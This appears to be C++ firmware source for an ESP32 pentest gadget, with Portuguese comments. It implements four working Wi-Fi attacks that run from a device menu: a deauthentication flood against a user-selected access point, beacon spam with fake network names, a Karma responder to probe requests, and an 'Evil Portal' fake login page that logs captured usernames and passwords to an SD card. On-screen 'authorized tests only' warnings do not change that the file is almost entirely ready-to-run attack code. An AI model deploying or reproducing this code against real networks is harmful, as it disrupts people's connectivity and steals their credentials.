#include "modules/wifiatk/wifi_attacks.h"
#include "hal/input_encoder.h"
#include "hal/power_pmu.h"
#include "hal/storage_sd.h"
#include "hal/logger.h"
#include "ui/display_ui.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include <DNSServer.h>
#include <WebServer.h>
#include <vector>

namespace {

// Limite de SSIDs do Beacon Spam: ataque com escopo fixo e pequeno, nao
// flood indiscriminado de dezenas/centenas de redes falsas.
constexpr int kMaxBeaconSsids = 10;
const char* kDefaultBeaconSsids[] = {
    "FBI Surveillance Van", "Pretty Fly for a WiFi", "Loading...",
    "Testando Rede", "Virus.exe", "Sem Internet Aqui",
    "Rede da Vizinha", "404 SSID Not Found"
};

uint8_t gTxBuf[256];

void sendRaw(const uint8_t* buf, int len) {
    esp_wifi_80211_tx(WIFI_IF_STA, buf, len, false);
}

void buildMgmtHeader(uint8_t* buf, uint8_t fc0, uint8_t fc1,
                      const uint8_t* addr1, const uint8_t* addr2, const uint8_t* addr3,
                      uint16_t seq) {
    buf[0] = fc0; buf[1] = fc1;
    buf[2] = 0x00; buf[3] = 0x00; // duration
    memcpy(buf + 4, addr1, 6);
    memcpy(buf + 10, addr2, 6);
    memcpy(buf + 16, addr3, 6);
    buf[22] = (seq << 4) & 0xFF;
    buf[23] = (seq >> 4) & 0xFF;
}

void sendDeauthFrame(const uint8_t* bssid, const uint8_t* station, uint16_t seq) {
    uint8_t buf[26];
    buildMgmtHeader(buf, 0xC0, 0x00, station, bssid, bssid, seq);
    buf[24] = 0x07; buf[25] = 0x00; // reason: class 3 frame from nonassociated station
    sendRaw(buf, sizeof(buf));
}

int buildBeaconOrProbeResp(uint8_t* buf, uint8_t subtypeFc0, const uint8_t* dest,
                            const uint8_t* bssid, const char* ssid, uint8_t channel, uint16_t seq) {
    int n = 0;
    buildMgmtHeader(buf, subtypeFc0, 0x00, dest, bssid, bssid, seq);
    n = 24;
    // Timestamp (8 bytes, zero = nao sincronizado)
    memset(buf + n, 0, 8); n += 8;
    buf[n++] = 0x64; buf[n++] = 0x00; // beacon interval (100 TU)
    buf[n++] = 0x01; buf[n++] = 0x04; // capability: ESS + privacy off (rede aberta)
    size_t ssidLen = strlen(ssid);
    if (ssidLen > 32) ssidLen = 32;
    buf[n++] = 0x00; buf[n++] = (uint8_t)ssidLen; // tag SSID
    memcpy(buf + n, ssid, ssidLen); n += ssidLen;
    // Supported rates
    uint8_t rates[] = { 0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C };
    memcpy(buf + n, rates, sizeof(rates)); n += sizeof(rates);
    buf[n++] = 0x03; buf[n++] = 0x01; buf[n++] = channel; // DS Parameter Set
    return n;
}

void randomMac(uint8_t* mac) {
    for (int i = 0; i < 6; i++) mac[i] = (uint8_t)random(0, 256);
    mac[0] = (mac[0] & 0xFC) | 0x02; // local, unicast
}

// ---------------------------------------------------------------------
// Deauth direcionado (1 AP por vez, selecionado pelo usuario)
// ---------------------------------------------------------------------
void runDeauthSingleTarget() {
    WiFi.mode(WIFI_MODE_STA);
    DisplayUI::drawToast("Escaneando redes...", false, 400);
    int n = WiFi.scanNetworks(false, true);
    if (n <= 0) {
        DisplayUI::drawToast("Nenhuma rede encontrada", true, 1000);
        WiFi.scanDelete();
        return;
    }
    std::vector<String> items;
    for (int i = 0; i < n; i++) {
        items.push_back(WiFi.SSID(i) + " (ch" + String(WiFi.channel(i)) + ")");
    }
    int sel = 0;
    DisplayUI::drawListScreen("ESCOLHA O ALVO (1 AP)", items, sel);
    bool chosen = false;
    while (!chosen) {
        PowerPmu::feedWatchdog();
        InputEvent ev = InputEncoder::poll();
        if (ev == InputEvent::Back) { WiFi.scanDelete(); return; }
        if (ev == InputEvent::ComboLauncher) PowerPmu::returnToLauncher();
        if (ev == InputEvent::Down && sel + 1 < n) { sel++; DisplayUI::drawListScreen("ESCOLHA O ALVO (1 AP)", items, sel); }
        else if (ev == InputEvent::Up && sel > 0) { sel--; DisplayUI::drawListScreen("ESCOLHA O ALVO (1 AP)", items, sel); }
        else if (ev == InputEvent::Select) chosen = true;
        delay(15);
    }

    uint8_t bssid[6];
    memcpy(bssid, WiFi.BSSID(sel), 6);
    uint8_t channel = (uint8_t)WiFi.channel(sel);
    String ssid = WiFi.SSID(sel);
    WiFi.scanDelete();

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);

    const uint8_t broadcast[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
    uint32_t sent = 0;
    uint16_t seq = 0;
    Logger::info("WFATK", "Deauth iniciado em " + ssid);

    auto render = [&]() {
        DisplayUI::drawInfoBox("DEAUTH - 1 ALVO", {
            "ATENCAO: so para testes autorizados!",
            "Alvo:   " + ssid,
            "Canal:  " + String(channel),
            "Pacotes enviados: " + String(sent)
        }, "Back: Parar");
    };
    render();
    uint32_t lastDraw = millis();
    while (true) {
        PowerPmu::feedWatchdog();
        InputEvent ev = InputEncoder::poll();
        if (ev == InputEvent::Back) break;
        if (ev == InputEvent::ComboLauncher) PowerPmu::returnToLauncher();
        sendDeauthFrame(bssid, broadcast, seq++);
        sent++;
        if (millis() - lastDraw > 250) { lastDraw = millis(); render(); }
        delay(20);
    }
    Logger::info("WFATK", "Deauth finalizado em " + ssid + " (" + String(sent) + " pacotes)");
    DisplayUI::drawToast("Deauth parado", false, 700);
}

// ---------------------------------------------------------------------
// Beacon Spam (lista fixa e pequena, nao flood descontrolado)
// ---------------------------------------------------------------------
void runBeaconSpam() {
    std::vector<String> ssids;
    String fileContent;
    if (StorageSD::isMounted() && StorageSD::readTextFile("/blacksh33p/beacon_ssids.txt", fileContent, 2048)) {
        int startIdx = 0;
        while (startIdx < (int)fileContent.length() && (int)ssids.size() < kMaxBeaconSsids) {
            int nl = fileContent.indexOf('\n', startIdx);
            String line = (nl < 0) ? fileContent.substring(startIdx) : fileContent.substring(startIdx, nl);
            line.trim();
            if (line.length() > 0) ssids.push_back(line);
            if (nl < 0) break;
            startIdx = nl + 1;
        }
    }
    if (ssids.empty()) {
        for (size_t i = 0; i < sizeof(kDefaultBeaconSsids) / sizeof(kDefaultBeaconSsids[0]); i++) {
            ssids.push_back(String(kDefaultBeaconSsids[i]));
        }
    }

    WiFi.mode(WIFI_MODE_STA);
    esp_wifi_set_promiscuous(false);
    const uint8_t broadcast[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
    const int channels[] = { 1, 6, 11 };
    uint32_t sent = 0;
    uint16_t seq = 0;
    int chIdx = 0;

    auto render = [&]() {
        DisplayUI::drawInfoBox("BEACON SPAM", {
            "ATENCAO: so para testes autorizados!",
            "SSIDs na lista: " + String((int)ssids.size()),
            "Beacons enviados: " + String(sent),
            "/blacksh33p/beacon_ssids.txt para lista propria"
        }, "Back: Parar");
    };
    render();
    uint32_t lastDraw = millis();
    while (true) {
        PowerPmu::feedWatchdog();
        InputEvent ev = InputEncoder::poll();
        if (ev == InputEvent::Back) break;
        if (ev == InputEvent::ComboLauncher) PowerPmu::returnToLauncher();

        uint8_t channel = (uint8_t)channels[chIdx];
        esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
        for (size_t i = 0; i < ssids.size(); i++) {
            uint8_t bssid[6];
            randomMac(bssid);
            int len = buildBeaconOrProbeResp(gTxBuf, 0x80, broadcast, bssid, ssids[i].c_str(), channel, seq++);
            sendRaw(gTxBuf, len);
            sent++;
            delay(8);
        }
        chIdx = (chIdx + 1) % 3;
        if (millis() - lastDraw > 250) { lastDraw = millis(); render(); }
    }
    DisplayUI::drawToast("Beacon Spam parado", false, 700);
}

// ---------------------------------------------------------------------
// Karma: responde Probe Request com Probe Response da SSID pedida
// ---------------------------------------------------------------------
volatile bool gKarmaHit = false;
String gKarmaLastSsid;
uint8_t gKarmaLastSta[6];
volatile uint32_t gKarmaCount = 0;

void IRAM_ATTR karmaSnifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t* d = pkt->payload;
    uint16_t len = pkt->rx_ctrl.sig_len;
    if (len < 26) return;
    uint8_t subtype = (d[0] & 0xF0) >> 4;
    if (subtype != 0x4) return; // Probe Request
    uint8_t tagLen = d[25];
    if (tagLen == 0 || tagLen > 32 || len < (uint16_t)(26 + tagLen)) return;
    if (gKarmaHit) return; // ja tem um pendente, processa antes de pegar outro
    gKarmaLastSsid = "";
    for (int i = 0; i < tagLen; i++) gKarmaLastSsid += (char)d[26 + i];
    memcpy(gKarmaLastSta, d + 10, 6); // addr2 = station
    gKarmaHit = true;
}

void runKarma() {
    WiFi.mode(WIFI_MODE_STA);
    esp_wifi_set_promiscuous_rx_cb(&karmaSnifferCb);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);
    gKarmaHit = false;
    gKarmaCount = 0;
    String lastAnswered = "(nenhuma ainda)";

    auto render = [&]() {
        DisplayUI::drawInfoBox("KARMA ATTACK", {
            "ATENCAO: so para testes autorizados!",
            "Responde Probe Request com a SSID pedida.",
            "Respostas enviadas: " + String(gKarmaCount),
            "Ultima SSID: " + lastAnswered
        }, "Back: Parar");
    };
    render();
    uint32_t lastDraw = millis();
    while (true) {
        PowerPmu::feedWatchdog();
        InputEvent ev = InputEncoder::poll();
        if (ev == InputEvent::Back) break;
        if (ev == InputEvent::ComboLauncher) PowerPmu::returnToLauncher();
        if (gKarmaHit) {
            uint8_t fakeBssid[6];
            randomMac(fakeBssid);
            int len = buildBeaconOrProbeResp(gTxBuf, 0x50, gKarmaLastSta, fakeBssid, gKarmaLastSsid.c_str(), 6, gKarmaCount);
            esp_wifi_set_promiscuous(false);
            sendRaw(gTxBuf, len);
            esp_wifi_set_promiscuous(true);
            gKarmaCount++;
            lastAnswered = gKarmaLastSsid;
            gKarmaHit = false;
            render();
            lastDraw = millis();
        }
        if (millis() - lastDraw > 400) { lastDraw = millis(); render(); }
        delay(10);
    }
    esp_wifi_set_promiscuous(false);
    DisplayUI::drawToast("Karma parado", false, 700);
}

// ---------------------------------------------------------------------
// Evil Portal: AP aberto + DNS catch-all + pagina de login generica,
// credenciais submetidas sao gravadas no SD para o pentester revisar.
// ---------------------------------------------------------------------
const char kPortalHtml[] PROGMEM = R"HTML(
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Acesso a Rede</title>
<style>body{font-family:sans-serif;background:#111;color:#eee;display:flex;align-items:center;
justify-content:center;height:100vh;margin:0}form{background:#1b1b1b;padding:24px;border-radius:8px;width:280px}
h2{margin-top:0}input{width:100%;padding:8px;margin:6px 0;border-radius:4px;border:1px solid #444;
background:#222;color:#eee;box-sizing:border-box}button{width:100%;padding:10px;background:#2563eb;
border:none;border-radius:4px;color:#fff;margin-top:10px}</style></head><body>
<form method="POST" action="/login">
<h2>Autenticacao de Rede Necessaria</h2>
<input name="user" placeholder="Usuario" autocomplete="off">
<input name="pass" type="password" placeholder="Senha" autocomplete="off">
<button type="submit">Conectar</button>
</form></body></html>
)HTML";

const char kPortalThanks[] PROGMEM =
    "<!DOCTYPE html><html><body style='font-family:sans-serif;background:#111;color:#eee;"
    "display:flex;align-items:center;justify-content:center;height:100vh'>"
    "<h3>Conectando...</h3></body></html>";

void runEvilPortal() {
    String ssid = "Free_WiFi";
    String cfg;
    if (StorageSD::isMounted() && StorageSD::readTextFile("/blacksh33p/evilportal_ssid.txt", cfg, 128)) {
        cfg.trim();
        if (cfg.length() > 0) ssid = cfg;
    }

    WiFi.mode(WIFI_AP);
    WiFi.softAP(ssid.c_str());
    IPAddress apIp = WiFi.softAPIP();

    DNSServer dns;
    dns.start(53, "*", apIp);

    WebServer server(80);
    server.on("/", HTTP_GET, [&server]() {
        server.send_P(200, "text/html", kPortalHtml);
    });
    server.on("/login", HTTP_POST, [&server]() {
        String user = server.hasArg("user") ? server.arg("user") : "";
        String pass = server.hasArg("pass") ? server.arg("pass") : "";
        String line = "[" + String(millis()) + "] user=\"" + user + "\" pass=\"" + pass + "\"\n";
        StorageSD::writeFileBytes("/blacksh33p/captures/evilportal_log.txt",
                                   (const uint8_t*)line.c_str(), line.length(), true);
        Logger::info("WFATK", "Evil Portal capturou credenciais");
        server.send_P(200, "text/html", kPortalThanks);
    });
    server.onNotFound([&server, &apIp]() {
        server.sendHeader("Location", String("http://") + apIp.toString() + "/", true);
        server.send(302, "text/plain", "");
    });
    server.begin();

    uint32_t captures = 0;
    auto render = [&]() {
        DisplayUI::drawInfoBox("EVIL PORTAL", {
            "ATENCAO: so para testes autorizados!",
            "SSID:   " + ssid + " (aberta)",
            "IP:     " + apIp.toString(),
            "Log:    /blacksh33p/captures/evilportal_log.txt"
        }, "Back: Parar");
    };
    render();
    uint32_t lastDraw = millis();
    while (true) {
        PowerPmu::feedWatchdog();
        dns.processNextRequest();
        server.handleClient();
        InputEvent ev = InputEncoder::poll();
        if (ev == InputEvent::Back) break;
        if (ev == InputEvent::ComboLauncher) PowerPmu::returnToLauncher();
        if (millis() - lastDraw > 1000) { lastDraw = millis(); render(); }
        delay(5);
    }
    server.close();
    dns.stop();
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_OFF);
    DisplayUI::drawToast("Evil Portal parado", false, 700);
}

} // namespace

void WifiAttacks::runMenu() {
    const std::vector<String> items = {
        "Deauth (1 alvo selecionado)",
        "Beacon Spam (lista fixa)",
        "Karma Attack",
        "Evil Portal (AP + Login Falso)"
    };
    int sel = 0;
    DisplayUI::drawListScreen("ATAQUES WIFI DIRECIONADOS", items, sel);

    while (true) {
        PowerPmu::feedWatchdog();
        InputEvent ev = InputEncoder::poll();
        if (ev == InputEvent::Back) break;
        if (ev == InputEvent::ComboLauncher) PowerPmu::returnToLauncher();
        if (ev == InputEvent::Down && sel + 1 < (int)items.size()) { sel++; DisplayUI::drawListScreen("ATAQUES WIFI DIRECIONADOS", items, sel); }
        else if (ev == InputEvent::Up && sel > 0) { sel--; DisplayUI::drawListScreen("ATAQUES WIFI DIRECIONADOS", items, sel); }
        else if (ev == InputEvent::Select) {
            if (sel == 0) runDeauthSingleTarget();
            else if (sel == 1) runBeaconSpam();
            else if (sel == 2) runKarma();
            else if (sel == 3) runEvilPortal();
            DisplayUI::drawListScreen("ATAQUES WIFI DIRECIONADOS", items, sel);
        }
        delay(15);
    }
}
